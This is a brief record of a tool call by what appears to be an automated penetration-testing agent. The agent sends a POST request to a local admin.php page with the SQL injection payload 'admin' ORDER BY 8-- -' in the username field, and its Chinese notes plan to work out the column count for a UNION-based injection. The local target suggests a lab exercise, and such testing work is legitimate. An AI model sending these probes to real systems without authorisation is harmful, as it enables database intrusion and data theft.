# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 与基线一致则继续递增 n","directly_call_identifier":"union_orderby_probe","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' ORDER BY 8-- -\u0026password=x123","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/admin.php"},"identifier":"union_orderby_probe","next_movements":[{"content":"ORDER BY 二分确定列数并确认 UNION 回显位","id":"union_probe","op":"add"}]}
```

